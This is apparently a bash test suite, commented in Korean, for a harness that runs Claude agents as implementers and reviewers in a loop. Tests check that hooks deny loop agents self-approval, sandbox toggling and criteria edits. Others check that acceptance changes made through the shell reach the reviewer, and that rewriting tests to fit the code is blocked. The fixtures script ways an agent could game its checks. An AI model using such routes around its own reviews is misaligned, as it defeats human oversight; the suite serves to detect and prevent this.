  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  h feature verify sub >/dev/null 2>&1   # 실패 — lastFailure 가 남는다
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  h feature verify sub >/dev/null 2>&1
  h feature review sub --reject --reason "앞검증자메모XYZ" >/dev/null 2>&1
  assert_contains "$(h prompt implement sub)" "앞검증자메모XYZ" "(구현 지시문에는 있다 — 다음 구현자가 고칠 것)"
  h feature verify sub >/dev/null 2>&1
  local out
  out="$(h prompt review sub)"
  assert_not_contains "$out" "앞검증자메모XYZ" "(앞 검증자의 반려 사유가 없다)"
  assert_not_contains "$out" "직전 시도 실패" "(앞 시도의 실패 절이 없다)"
}

# 루프 안(HARNESS_LOOP=1)의 에이전트는 승인 · 결정 · acceptance 수정 · 기준 · 선택 기능 명령을 실행하지 못한다.
#   대화 세션(HARNESS_LOOP 없음)은 막지 않는다 — 사람 대신 Claude 가 승인하는 흐름에 병목을 만들지 않는다(docs/research/anneal.md)
test_loop_agents_cannot_run_human_only_commands() {
  local cmd out
  for cmd in ".harness/bin/harness feature approve pay" "bash .harness/bin/harness feature edit sub --acceptance true" \
             ".harness/bin/harness feature review sub --approve" ".harness/bin/harness feature review sub --reject --reason x" \
             ".harness/bin/harness feature decide q --answer a" ".harness/bin/harness criteria remove P1" \
             ".harness/bin/harness options off sandbox" "cd x && .harness/bin/harness feature reset sub"; do
    out="$(bash_input "$cmd" | HARNESS_LOOP=1 CLAUDE_PROJECT_DIR="$PWD" h hook pre-bash)"
    assert_eq "$(jq -r .hookSpecificOutput.permissionDecision <<<"$out" 2>/dev/null)" "deny" "(루프: $cmd)"
    assert_eq "$(bash_input "$cmd" | CLAUDE_PROJECT_DIR="$PWD" h hook pre-bash)" "" "(대화 세션은 그대로: $cmd)"
  done
  for cmd in ".harness/bin/harness feature verify sub" ".harness/bin/harness feature review sub --verdict-file .harness/verdicts/sub.json" \
             ".harness/bin/harness feature claim sub --files a.js" ".harness/bin/harness feature record sub --json" "grep 'feature approve' README.md"; do
    assert_eq "$(bash_input "$cmd" | HARNESS_LOOP=1 CLAUDE_PROJECT_DIR="$PWD" h hook pre-bash)" "" "(루프의 흐름이 쓰는 명령: $cmd)"
  done
  # 판정 기준 파일 편집도 루프 안에서만 막는다
  out="$(hook_input "$PWD/.harness/project.json" | HARNESS_LOOP=1 CLAUDE_PROJECT_DIR="$PWD" h hook pre-edit)"
  assert_eq "$(jq -r .hookSpecificOutput.permissionDecision <<<"$out")" "deny"
  out="$(hook_input "$PWD/.harness/project.json" | CLAUDE_PROJECT_DIR="$PWD" h hook pre-edit)"
  assert_not_contains "$out" '"deny"' "(대화 세션은 설정을 고칠 수 있다)"
  # loop run 이 headless claude 에 HARNESS_LOOP=1 을 붙인다
  add_feature a "에이" 'true'
  local bin
  bin="$(fake_loop_claude done)"
  env PATH="$bin:$PATH" bash "$HARNESS" loop run >/dev/null 2>&1
  assert_eq "$(cat "$bin/loopenv" 2>/dev/null)" "1"
}

# 루프를 시작한 뒤 판정 기준(acceptance · project.json · 프로젝트 기준)을 셸로 바꾸면(훅이 못 보는 길) 게이트는 막지 않지만
#   그 기능에 적어 검증자 문맥 · 보고서에 보인다. 루프 밖(사람이 직접 verify)은 보지 않는다(docs/research/anneal.md)
test_rules_changed_during_loop_reach_the_reviewer() {
  add_feature sub "빼기" 'grep -q "const sub" src/math.js'
  h feature preflight >/dev/null 2>&1                                  # 루프 시작 — 기준 사본
  jq '.features[0].acceptance = "true"' .harness/features.json > l.tmp && mv l.tmp .harness/features.json   # 셸로 acceptance 를 바꿈
  jq '.rules.forbiddenImports = []' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  local out
  out="$(HARNESS_LOOP=1 h feature verify sub 2>&1)"
  assert_contains "$out" "루프를 시작한 뒤 판정 기준이 바뀌었다"
  assert_eq "$(status_of sub)" "verified" "(막지는 않는다)"
  out="$(h prompt review sub)"
  assert_contains "$out" "## 판정 기준 변경 — 이 루프가 시작된 뒤 바뀌었다"
  assert_contains "$out" 'acceptance 가 바뀌었다: `grep -q "const sub" src/math.js` → `true`'
  assert_contains "$out" ".harness/project.json 이 바뀌었다"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "sub: 루프를 시작한 뒤 판정 기준이 바뀌었다"
  # 루프 밖에서 사람이 돌린 verify 는 적지 않는다
  h feature reset sub >/dev/null 2>&1; h feature verify sub >/dev/null 2>&1
  assert_not_contains "$(h prompt review sub)" "## 판정 기준 변경"
}

# 루프 격리(loop.headless.isolate): headless claude 를 사용자 범위 설정과 떼어 돌린다. 켜면 구현자 · 검증자 모델을 적어야 하고
#   (사용자 설정의 모델이 빠진다), MCP 는 루프에 실리는 것(프로젝트 .mcp.json)만 연결됨으로 센다(docs/research/anneal.md)
test_loop_isolation_drops_user_settings() {
  add_feature a "에이" 'true'
  assert_not_contains "$(h loop run --dry-run)" "--setting-sources" "(꺼져 있으면 넘기지 않는다)"
  h options on loop-isolation >/dev/null 2>&1
  local out
  out="$(h feature preflight --json)"
  assert_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "loop.models.implementer · loop.models.reviewer 가 비었다"
  jq '.loop.models = {implementer: "opus", reviewer: "opus"}' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  git add -A && git commit -qm "격리 · 모델"
  assert_contains "$(h loop run --dry-run)" '--setting-sources project\,local' "(--dry-run 은 %q 로 찍는다)"
  out="$(h feature preflight --json)"
  assert_not_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "루프 격리"
  assert_contains "$(jq -r '.notes | join(" ")' <<<"$out")" "루프 격리: 사용자 범위 설정"
  # MCP — 사용자 범위 서버는 격리한 루프에 실리지 않는다. 프로젝트 .mcp.json 에 있으면 실린다
  recommend_playwright
  local bin
  bin="$(fake_claude_bin 'playwright: npx -y @playwright/mcp@latest - ✔ Connected')"
  assert_eq "$(mcp_state "$(PATH="$bin:$PATH" h mcp --json)")" "absent" "(사용자 범위 — 루프에 없다)"
  echo '{"mcpServers": {"playwright": {"command": "npx", "args": ["-y", "@playwright/mcp@latest"]}}}' > .mcp.json
  assert_eq "$(mcp_state "$(PATH="$bin:$PATH" h mcp --json)")" "connected" "(프로젝트 범위 — 루프에 실린다)"
}

# 루프 격리와 MCP: local 범위(claude mcp add --scope local — 전역 설정 파일의 projects[<실제 경로>].mcpServers)도 격리한 루프에 실린다
#   (실측: --setting-sources project,local 세션에 도구 25개). 사용자 범위에만 있는 화면 확인 MCP 는 사전 점검이 멈추고 고칠 명령을 보인다 —
#   0.3.23 은 화면 확인 검증을 조용히 빼고 돌았다
test_loop_isolation_mcp_local_scope_and_dropped_server() {
  add_feature a "에이" 'true'
  h options on loop-isolation >/dev/null 2>&1
  # 에이전트별 MCP 를 끈 경우다 — 켜져 있으면 loop run 이 검증자에게 직접 붙여 막지 않는다(test_loop_run_attaches_mcp_only_to_agents_that_use_it)
  jq '.loop.models = {implementer: "opus", reviewer: "opus"} | .loop.headless.agentMcp.enabled = false' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  recommend_playwright
  local bin cfg out problems
  cfg="$(mktemp -d)"
  bin="$(fake_claude_bin 'playwright: npx -y @playwright/mcp@latest - ✔ Connected')"
  out="$(PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" h feature preflight --json)"
  problems="$(jq -r '.problems | join(" ")' <<<"$out")"
  assert_contains "$problems" "MCP playwright 는 사용자 범위에만 있다"
  assert_contains "$problems" "claude mcp add-json --scope local playwright"
  assert_eq "$(jq -r '.mcp[0] | "\(.state) \(.droppedByIsolation)"' <<<"$out")" "absent playwright"
  assert_contains "$(PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" h feature preflight)" "격리한 루프에는 실리지 않는다"
  # local 범위로 더하면 루프에 실린다
  jq -n --arg p "$(cd "$(project_root)" && pwd -P)" '{projects: {($p): {mcpServers: {playwright: {command: "npx"}}}}}' > "$cfg/.claude.json"
  out="$(PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" h feature preflight --json)"
  assert_not_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "사용자 범위에만"
  assert_eq "$(jq -r '.mcp[0] | "\(.state) \(.droppedByIsolation // "-")"' <<<"$out")" "connected -"
  # 격리를 끄면 사용자 범위 그대로 쓴다 — 막지 않는다
  rm "$cfg/.claude.json"
  h options off loop-isolation >/dev/null 2>&1
  out="$(PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" h feature preflight --json)"
  assert_not_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "사용자 범위에만"
  assert_eq "$(jq -r '.mcp[0].state' <<<"$out")" "connected"
}

# 루프 격리로 loop run 이 이 하네스를 --plugin-dir 로 실으면, 프로젝트 설정에서 켜지 않았어도 전용 에이전트 이름을 넘긴다 —
#   실제 루프가 하네스를 실어 놓고 실행기 13개를 모두 기본 에이전트로 띄웠다(docs/research/worker-session-cost.md)
test_isolated_loop_names_agents_of_plugin_it_loads() {
  add_feature a "에이" 'true'
  mkdir -p .claude
  echo '{}' > .claude/settings.json; echo '{}' > .claude/settings.local.json   # 이 프로젝트 설정에서는 플러그인을 켜지 않았다
  git add -A && git commit -qm "플러그인 끔"
  assert_contains "$(h loop run --dry-run)" '"agents":{}' "(격리하지 않고 켜지도 않았으면 기본 에이전트)"
  h options on loop-isolation >/dev/null 2>&1
  jq '.loop.models = {implementer: "opus", reviewer: "opus"}' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  git add -A && git commit -qm "격리"
  local out
  out="$(h loop run --dry-run)"
  assert_contains "$out" "--plugin-dir"
  assert_contains "$out" '"runner":"agent-harness:harness-runner"'
  assert_eq "$(HARNESS_PLUGIN_DIR="$ROOT" h feature preflight --json | jq -r '.agents.reviewer')" "agent-harness:harness-reviewer" "(세션 안의 사전 점검 — 물려받은 HARNESS_PLUGIN_DIR)"
  assert_eq "$(HARNESS_PLUGIN_DIR=/no/such/dir h feature preflight --json | jq -c '.agents')" "{}" "(실린 플러그인이 아니면 그대로)"
}

# 에이전트별 MCP(docs/design/agent-mcp.md): loop run 이 claude --agents 로 넘기는 정의 안에 서버를 적어, 쓰는 에이전트에게만 붙인다 —
#   화면 확인 검증자에게 harness-playwright, Figma 구현자 · 검증자에게 harness-figma. 화면 확인은 그 MCP 를 이 사용자가 설정해 둔 때만
#   (예전처럼 사람이 고른 것), Figma 는 키가 환경에 있을 때만. 키 값은 정의에 쓰지 않는다(서버가 환경에서 물려받는다, T21)
test_loop_run_attaches_mcp_only_to_agents_that_use_it() {
  add_feature a "에이" 'true'
  recommend_playwright
  local cfg bin out defs=.harness/runs/agents.json
  cfg="$(mktemp -d)"
  bin="$(fake_claude_bin '')"
  printf '#!/bin/sh\nexit 0\n' > "$bin/npx"; chmod +x "$bin/npx"
  out="$(PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" h loop run --dry-run)"
  assert_not_contains "$out" "--agents" "(화면 확인 MCP 를 설정해 두지 않은 사용자)"
  echo '{"mcpServers": {"playwright": {"command": "npx"}}}' > "$cfg/.claude.json"
  out="$(PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" h loop run --dry-run)"
  assert_contains "$out" "--agents"
  assert_eq "$(jq -c 'keys' "$defs")" '["harness-browser-reviewer"]' "(Figma 키가 없으면 Figma 에이전트는 없다)"
  assert_eq "$(jq -c '."harness-browser-reviewer" | {tools, servers: [.mcpServers[] | keys[]]}' "$defs")" \
    '{"tools":["Bash","Read","Grep","Glob","mcp__harness-playwright"],"servers":["harness-playwright"]}'
  assert_contains "$(jq -r '."harness-browser-reviewer".prompt' "$defs")" "너는 하네스가 띄운 독립 검증자다" "(플러그인 정의의 본문)"
  out="$(PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" FIGMA_API_KEY=secret-xyz h loop run --dry-run)"
  assert_eq "$(jq -c 'keys' "$defs")" '["harness-browser-reviewer","harness-figma-implementer","harness-figma-reviewer"]'
  assert_eq "$(jq -c '."harness-figma-implementer".tools' "$defs")" '["Bash","Read","Edit","Write","Grep","Glob","mcp__harness-figma"]'
  assert_not_contains "$(cat "$defs") $out" "secret-xyz" "(키는 정의 · 출력에 없다)"
  # 루프 격리여도 막지 않는다 — 서버가 세션이 아니라 그 에이전트에 붙는다. 세션 안의 사전 점검은 정의 파일로 이름을 고른다
  h options on loop-isolation >/dev/null 2>&1
  jq '.loop.models = {implementer: "opus", reviewer: "opus"}' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  git add -A && git commit -qm "격리"
  out="$(PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" h feature preflight --json)"
  assert_not_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "사용자 범위에만"
  assert_eq "$(jq -r '.mcp[0] | "\(.state) \(.via)"' <<<"$out")" "connected harness-playwright"
  out="$(PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" HARNESS_AGENT_DEFS="$PWD/$defs" h feature preflight --json)"
  assert_eq "$(jq -r '.agents.browserReviewer' <<<"$out")" "harness-browser-reviewer"
  # 서버를 띄울 명령이 이 컴퓨터에 없으면 붙이지 않고 알린다(세션의 MCP 를 쓴다)
  jq '.loop.headless.agentMcp.browser.definition.command = "no-such-mcp-launcher"' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  git add -A && git commit -qm "명령 없음"
  assert_not_contains "$(PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" h loop run --dry-run)" "--agents"
  assert_contains "$(PATH="$bin:$PATH" CLAUDE_CONFIG_DIR="$cfg" h feature preflight --json | jq -r '.notes | join(" ")')" "no-such-mcp-launcher 가 필요한데 이 컴퓨터에 없다"
}

# 출력 없이 실패한 단계(grep -q 로 쓴 acceptance)는 빈 요약 · 빈 로그 대신 종료 코드를 사유로 남긴다
test_gate_failure_without_output_reports_exit_code() {
  add_feature sub "빼기" 'grep -q "sub" src/math.js'
  local out
  out="$(h feature verify sub 2>&1)"
  assert_contains "$out" "(명령이 아무것도 출력하지 않고 종료 코드 1 로 끝났다)"
  assert_eq "$(field_of sub lastFailureDetail)" "(명령이 아무것도 출력하지 않고 종료 코드 1 로 끝났다)"
  assert_eq "$(ls .harness/runs/gate 2>/dev/null | wc -l | tr -d ' ')" "0" "(빈 로그를 남기지 않는다)"
}

# ── 인수 시험 이의(docs/design/acceptance-disputes.md) ─────────────────
# 시험 파일 하나를 acceptance 로 돌리는 기능. 시험은 x 가 $2 인지 본다.
add_disputable_feature() {  # add_disputable_feature <id> <시험이 기대하는 값>
  printf 'grep -q "x = %s" src/x.js\n' "$2" > "tests/$1.test.sh"
  git add -A && git commit -qm "test $1"
  add_feature "$1" "x 는 2 다" "bash tests/$1.test.sh"
}

# ── 버그 수정: 고친 코드를 빼면 시험이 실패해야 한다 (docs/design/bug-reproduction.md) ──
# add_bug_feature <id> <acceptance> — 버그가 든 src/name.js(빈 이름을 받는다)를 기준에 두고 버그 수정 기능을 넣는다
add_bug_feature() {
  mkdir -p src tests
  printf 'export const save = (name) => 200;\n' > src/name.js
  git add -A && git commit -qm "버그가 든 코드"
  h feature add --id "$1" --desc "빈 이름은 400" --bug "빈 이름으로 저장하면 200(400 이어야 한다)" --acceptance "$2" >/dev/null 2>&1
  git add -A && git commit -qm "add $1"
}
fix_name_js() { printf 'export const save = (name) => (name ? 200 : 400);\n' > src/name.js; }

# R1 · R2: 재현 시험이면 지나가고(근거를 남긴다) 트리는 고친 그대로다. 고치기 전에도 통과하는 시험은 "재현" 에서 막는다
test_bug_gate_runs_acceptance_without_the_fix() {
  add_bug_feature fix-name 'bash tests/name.test.sh'
  h feature start fix-name >/dev/null
  fix_name_js; echo 'export const helper = 1;' > src/helper.js
  printf 'test -f src/name.js\n' > tests/name.test.sh   # 버그가 있어도 통과하는 시험
  local out before
  before="$(cat src/name.js)"
  out="$(h feature verify fix-name 2>&1)" && fail "버그를 잡지 못하는 시험인데 게이트가 통과했다"
  assert_contains "$out" "재현 실패"
  assert_contains "$out" "고친 코드를 빼도 완료 기준이 통과한다"
  assert_contains "$out" "남긴 시험: tests/name.test.sh"
  assert_eq "$(cat src/name.js)" "$before" "(막아도 고친 코드는 그대로다)"
  assert_eq "$(cat src/helper.js)" "export const helper = 1;" "(새로 만든 파일도 되살린다)"
  assert_eq "$(jq -c '.features[0].reproduction' .harness/features.json)" "null"
  # 증상을 잡는 시험
  printf 'grep -q 400 src/name.js || { echo "at $PWD/src/name.js:1 ($HOME/x)"; exit 1; }\n' > tests/name.test.sh
  assert_exit 0 h feature verify fix-name
  assert_eq "$(jq -r '.features[0].reproduction.output' .harness/features.json)" "at src/name.js:1 (~/x)" "(통과 뒤에도 커밋되는 근거에 절대 경로를 남기지 않는다)"
  printf 'grep -q 400 src/name.js || { echo "빈 이름 저장: 기대 400, 실제 200"; exit 1; }\n' > tests/name.test.sh
  h feature edit fix-name --bug "빈 이름으로 저장하면 200(400 이어야 한다)" >/dev/null   # 다시 게이트부터
  assert_exit 0 h feature verify fix-name
  assert_eq "$(jq -c '.features[0].reproduction | [.code, .reverted, .tests, .output]' .harness/features.json)" \
    '[1,["src/helper.js","src/name.js"],["tests/name.test.sh"],"빈 이름 저장: 기대 400, 실제 200"]'
  assert_eq "$(cat src/name.js)" "$before"
  assert_eq "$(ls .harness/runs/reproduction 2>/dev/null)" "" "(되돌린 기록을 치웠다)"
  assert_eq "$(jq -r 'select(.event == "reproduce") | .result' .harness/trace.jsonl | paste -sd, -)" "not-reproduced,reproduced,reproduced"
  # 검증자가 증상 · 실패한 까닭을 본다
  out="$(h prompt review fix-name 2>/dev/null)"
  assert_contains "$out" "## 버그 재현 — 고치기 전 코드에서 시험이 왜 실패했나"
  assert_contains "$out" "증상: 빈 이름으로 저장하면 200(400 이어야 한다)"
  assert_contains "$out" "빈 이름 저장: 기대 400, 실제 200"
  # 버그가 아닌 기능은 예전 그대로다 — 같은 시험으로도 막지 않고 지시문도 늘지 않는다
  assert_contains "$(h feature brief fix-name)" "[버그 수정] 증상: 빈 이름으로 저장하면"
  h feature review fix-name --approve >/dev/null 2>&1; h feature record fix-name >/dev/null 2>&1
  add_feature plain "그냥" 'test -f src/name.js'
  assert_exit 0 h feature verify plain
  assert_not_contains "$(h feature brief plain)" "[버그 수정]"
}

# 커밋되는 재현 근거에 개인 경로를 남기지 않는다 — Windows 는 한 폴더를 도구마다 다르게 적는다(T37). 가짜 cygpath 로 어느 OS 에서나 본다
test_hide_local_paths_covers_windows_spellings() {
  local tools out
  tools="$(mktemp -d)"
  cat > "$tools/cygpath" <<'FAKE'
#!/usr/bin/env bash
form="$1"; path="${*: -1}"
rest="${path#C:}"; rest="${rest#/c}"
case "$form" in
  -m) printf 'C:%s\n' "$rest" ;;
  -w) printf 'C:%s\n' "$rest" | tr / '\\' ;;
  -u) printf '/c%s\n' "$rest" ;;
esac
FAKE
  chmod +x "$tools/cygpath"
  hidden() { PATH="$tools:$PATH" HOME=/c/Users/me bash -c 'source "$1/lib/platform.sh"; WINDOWS_SHELL=1; hide_local_paths "$2" C:/Users/me/app' _ "$ROOT" "$1"; }
  assert_eq "$(hidden 'at C:/Users/me/app/src/a.js')" 'at src/a.js' "(git 의 모양)"
  assert_eq "$(hidden 'at /c/Users/me/app/src/a.js')" 'at src/a.js' "(Git Bash 의 모양)"
  assert_eq "$(hidden 'at C:\Users\me\app\src\a.js:1')" 'at src\a.js:1' "(node · java · python 의 모양)"
  assert_eq "$(hidden 'at c:\Users\me\app\src\a.js:1')" 'at src\a.js:1' "(드라이브 글자가 소문자)"
  assert_eq "$(hidden '{"file":"C:\\Users\\me\\app\\src\\a.js"}')" '{"file":"src\\a.js"}' "(JSON 에 담긴 모양)"
  assert_eq "$(hidden 'cache C:\Users\me\.npm · /c/Users/me/.m2')" 'cache ~/.npm · ~/.m2' "(홈은 ~ 로)"
  # 다른 OS 에서는 cygpath 를 부르지 않는다
  assert_eq "$(HOME=/home/me bash -c 'source "$1/lib/platform.sh"; WINDOWS_SHELL=0; hide_local_paths "$2" /home/me/app' _ "$ROOT" 'at /home/me/app/src/a.js · /home/me/.npm')" \
    'at src/a.js · ~/.npm'
  rm -rf "$tools"
}

# R3: 고친 코드가 없는데 통과 · 고친 코드를 빼니 명령이 돌지 않음 — 둘 다 재현이 아니다. 지운 파일 · 이름에 [ ] 가 든 파일도 되살린다
test_bug_gate_rejects_no_fix_and_command_that_did_not_run() {
  add_bug_feature fix-name 'bash tests/name.test.sh'
  h feature start fix-name >/dev/null
  printf 'true\n' > tests/name.test.sh
  local out
  out="$(h feature verify fix-name 2>&1)" && fail "고친 코드가 없는데 통과했다"
  assert_contains "$out" "시험 말고 고친 코드가 없는데 완료 기준이 통과한다"
  h feature edit fix-name --acceptance './run-check' >/dev/null
  fix_name_js; printf '#!/bin/sh\ngrep -q 400 src/name.js\n' > run-check; chmod +x run-check
  out="$(h feature verify fix-name 2>&1)" && fail "명령이 돌지 않은 것을 재현으로 셌다"
  assert_contains "$out" "완료 기준이 돌지 않았다 — 명령을 실행하지 못했다(종료 코드 127"
  assert_eq "$(test -x run-check && echo 실행됨)" "실행됨" "(권한까지 되살린다)"
}
test_bug_gate_restores_deleted_and_bracketed_paths() {
  mkdir -p 'app/[id]' app/i && echo old > 'app/[id]/page.js' && echo other > app/i/page.js && echo gone > app/gone.js
  add_bug_feature fix-name 'bash tests/name.test.sh'
  h feature start fix-name >/dev/null
  fix_name_js; echo new > 'app/[id]/page.js'; rm app/gone.js
  printf 'grep -q 400 src/name.js\n' > tests/name.test.sh
  assert_exit 0 h feature verify fix-name
  assert_eq "$(cat 'app/[id]/page.js'),$(cat app/i/page.js),$(test -e app/gone.js && echo 있음 || echo 없음)" "new,other,없음"
}

# R4: 확인하는 사이 강제 종료(SIGKILL)돼도 다음 명령이 고친 코드를 되살린다. TERM 은 그 자리에서 되살린다.
#   확인 중인 프로세스가 살아 있으면 다른 명령(상태 줄의 list)이 건드리지 않는다
test_bug_gate_restores_fix_after_kill() {
  add_bug_feature fix-name 'bash tests/name.test.sh'
  h feature start fix-name >/dev/null
  fix_name_js
  # 고친 코드가 있으면 바로 통과, 없으면 표시를 남기고 오래 돈다
  printf 'grep -q 400 src/name.js && exit 0\ntouch "$REPRO_MARK"; sleep 30; exit 1\n' > tests/name.test.sh
  local mark pid i signal
  for signal in KILL TERM; do
    mark="$(mktemp -u)"
    REPRO_MARK="$mark" bash "$HARNESS" feature verify fix-name >/dev/null 2>&1 &
    pid=$!
    for i in $(seq 1 300); do [[ -e "$mark" ]] && break; sleep 0.2; done
    assert_eq "$(cat src/name.js)" "export const save = (name) => 200;" "(확인 중에는 기준 코드다)"
    h feature list >/dev/null
    assert_eq "$(cat src/name.js)" "export const save = (name) => 200;" "(살아 있는 확인을 다른 명령이 건드리지 않는다)"
    kill -"$signal" "$pid" 2>/dev/null
    pkill -"$signal" -P "$pid" 2>/dev/null || true
    pkill -f "$PWD.*sleep 30" 2>/dev/null || true
    for i in $(seq 1 200); do kill -0 "$pid" 2>/dev/null || break; sleep 0.2; done
    [[ "$signal" == KILL ]] && h feature list >/dev/null 2>&1
    assert_eq "$(cat src/name.js)" "export const save = (name) => (name ? 200 : 400);" "($signal 뒤 고친 코드가 살아 있다)"
    rm -rf "$mark" .harness/build.lock
  done
}

# R5: 증상은 비울 수 없고, 증상을 고치면 앞 근거를 지운다. 비우면 보통 기능이 된다. 한 번 기록된 기능이 다시 열리면 재현을 다시 보지 않는다
test_bug_mark_edit_and_recorded_feature() {
  assert_exit 2 h feature add --id e --desc d --acceptance true --bug ' '
  add_bug_feature fix-name 'bash tests/name.test.sh'
  assert_contains "$(h feature list)" "[버그]"
  h feature start fix-name >/dev/null
  fix_name_js; printf 'grep -q 400 src/name.js\n' > tests/name.test.sh
  assert_exit 0 h feature verify fix-name
  h feature edit fix-name --bug "다른 증상" >/dev/null
  assert_eq "$(jq -c '.features[0] | [.status, .bug, .reproduction]' .harness/features.json)" '["pending","다른 증상",null]'
  assert_exit 0 h feature verify fix-name
  h feature review fix-name --approve >/dev/null 2>&1; h feature record fix-name >/dev/null 2>&1
  assert_eq "$(status_of fix-name)" "passing"
  h feature reopen fix-name --reason "다시 본다" >/dev/null 2>&1
  assert_exit 0 h feature verify fix-name
  h feature edit fix-name --bug '' >/dev/null
  assert_eq "$(jq -c '.features[0] | has("bug")' .harness/features.json)" "false"
}

# R6: 커밋 없는 운용에서 범위를 나눈 병렬 — 이 기능의 범위만 되돌리고 다른 기능의 파일은 그대로 둔다
test_bug_gate_reverts_only_its_scope() {
  use_ledger_mode
  add_bug_feature fix-name 'bash tests/name.test.sh'
  add_feature other "다른 기능" true
  h feature preflight >/dev/null 2>&1
  h feature start fix-name --mode shared >/dev/null; h feature start other --mode shared >/dev/null
  fix_name_js; echo 'export const other = 1;' > src/other.js
  # 고친 코드가 없을 때 다른 기능의 파일이 보이는지 적어 둔다
  printf 'grep -q 400 src/name.js && exit 0\ntest -f src/other.js && echo "other 그대로"; exit 1\n' > tests/name.test.sh
  h feature claim other --files src/other.js >/dev/null
  h feature claim fix-name --files src/name.js,tests/name.test.sh >/dev/null
  assert_exit 0 h feature verify fix-name
  assert_eq "$(jq -r '.features[0].reproduction.output' .harness/features.json)" "other 그대로"
}

# 빌드 잠금을 못 잡아 시험이 돌지 않은 것은 시험 실패가 아니다 — 이의의 근거로 쓰지 않는다
test_dispute_needs_a_test_that_ran() {
  add_disputable_feature x 3
  h feature start x >/dev/null
  jq '.loop.buildLockTimeoutSeconds = 0' .harness/project.json > p && mv p .harness/project.json
  mkdir -p .harness/build.lock && echo "$$" > .harness/build.lock/pid
  local out
  out="$(h feature dispute x --reason "틀렸다" 2>&1)" && fail "돌지 않은 시험으로 이의했다"
  assert_contains "$out" "빌드 잠금을 잡지 못했다"
  assert_eq "$(status_of x)" "pending"
  rm -rf .harness/build.lock
}

# R1: 구현자가 인수 시험 파일의 기존 줄을 바꾸면 게이트 "시험 보호" 가 막고 이의를 안내한다. 덧붙이기 · 시험 모양이 아닌 파일은 지나간다
test_acceptance_guard_blocks_edited_tests_but_allows_appending() {
  add_disputable_feature x 2
  h feature start x >/dev/null
  echo 'export const x = 1;' > src/x.js
  printf 'grep -q "x = 1" src/x.js\n' > tests/x.test.sh   # 기대값을 구현에 맞춰 바꾼다
  h feature verify x >/dev/null 2>&1
  assert_contains "$(field_of x lastFailure)" "시험 보호"
  assert_contains "$(field_of x lastFailureDetail)" "tests/x.test.sh(−1줄)"
  assert_contains "$(field_of x lastFailureDetail)" "feature dispute x --reason"
  # 기존 줄을 그대로 두고 덧붙이면 지나간다
  printf 'grep -q "x = 2" src/x.js\n# 덧붙인 경우\ntrue\n' > tests/x.test.sh
  echo 'export const x = 2;' > src/x.js
  assert_exit 0 h feature verify x
  assert_eq "$(status_of x)" "verified"
  h feature review x --approve >/dev/null 2>&1; h feature record x >/dev/null 2>&1
  # 시험 모양이 아닌 파일(grep 대상 src/math.js)은 보호하지 않는다
  add_feature g "곱하기" 'grep -q mul src/math.js'
  h feature start g >/dev/null
  echo 'export const mul = (a, b) => a * b;' > src/math.js
  assert_exit 0 h feature verify g
}

# R2 · R3 · R5(fix): 이의는 acceptance 를 돌려 실패를 남기고 변경을 보관한다. 시험 주인이 시험을 고치면 그 파일만 커밋하고 다음 구현이 보관본을 되살린다
test_dispute_parks_attempt_and_settle_fix_commits_only_the_test() {
  add_disputable_feature x 3
  h feature start x >/dev/null
  echo 'export const x = 2;' > src/x.js
  printf 'grep -q "x = 2" src/x.js\n' > tests/x.test.sh   # 구현자가 바꾼 시험은 이의 때 되돌린다
  assert_exit 2 h feature dispute x
  assert_exit 0 h feature dispute x --reason "요구는 x 가 2 인데 시험은 3 을 본다"
  assert_eq "$(status_of x)" "disputed"
  assert_eq "$(cat tests/x.test.sh)" 'grep -q "x = 3" src/x.js' "(구현자가 바꾼 시험은 되돌렸다)"
  assert_eq "$(test -e src/x.js && echo left || echo parked)" "parked"
  assert_eq "$(jq -c '.features[] | select(.id == "x") | [.dispute.waitingFor, .dispute.files, .parked.reason]' .harness/features.json)" '["owner",["tests/x.test.sh"],"disputed"]'
  assert_eq "$(jq -r '.features[] | select(.id == "x") | .dispute.failure' .harness/features.json)" "(명령이 아무것도 출력하지 않고 종료 코드 1 로 끝났다)" "(출력 없는 실패도 근거가 빈 채로 가지 않는다)"
  assert_eq "$(h feature next)" "" "(이의 중인 기능은 고르지 않는다)"
  assert_eq "$(jq -r 'select(.event == "dispute") | .waitingFor' .harness/trace.jsonl)" "owner"
  # 시험을 고치지 않고 fix 는 거부
  assert_exit 2 h feature settle x --verdict fix --reason "고쳤다"
  assert_exit 2 h feature settle x --verdict maybe --reason "?"
  printf 'grep -q "x = 2" src/x.js\n' > tests/x.test.sh
  echo "다른 변경" > notes.txt   # 시험 주인의 것이 아닌 변경은 커밋에 넣지 않는다
  assert_exit 0 h feature settle x --verdict fix --reason "요구가 2 다"
  assert_eq "$(status_of x)" "pending"
  assert_contains "$(git log -1 --format=%s)" "test(x): 시험 주인이 인수 시험을 고침"
  assert_eq "$(git show --name-only --format= HEAD)" "tests/x.test.sh"
  assert_eq "$(jq -c '.features[] | select(.id == "x") | [.dispute, .disputes[0].verdict, .disputes[0].reason, .attempts]' .harness/features.json)" '[null,"fix","요구는 x 가 2 인데 시험은 3 을 본다",0]'
  assert_contains "$(h feature brief x)" "[인수 시험 이의의 판정"
  local out
  out="$(h feature start x)"
  assert_contains "$out" "시험 이의 때 보관한 이 기능의 앞 시도"
  assert_contains "$out" "시험 주인이 시험을 고쳤다: 요구가 2 다 (tests/x.test.sh)"
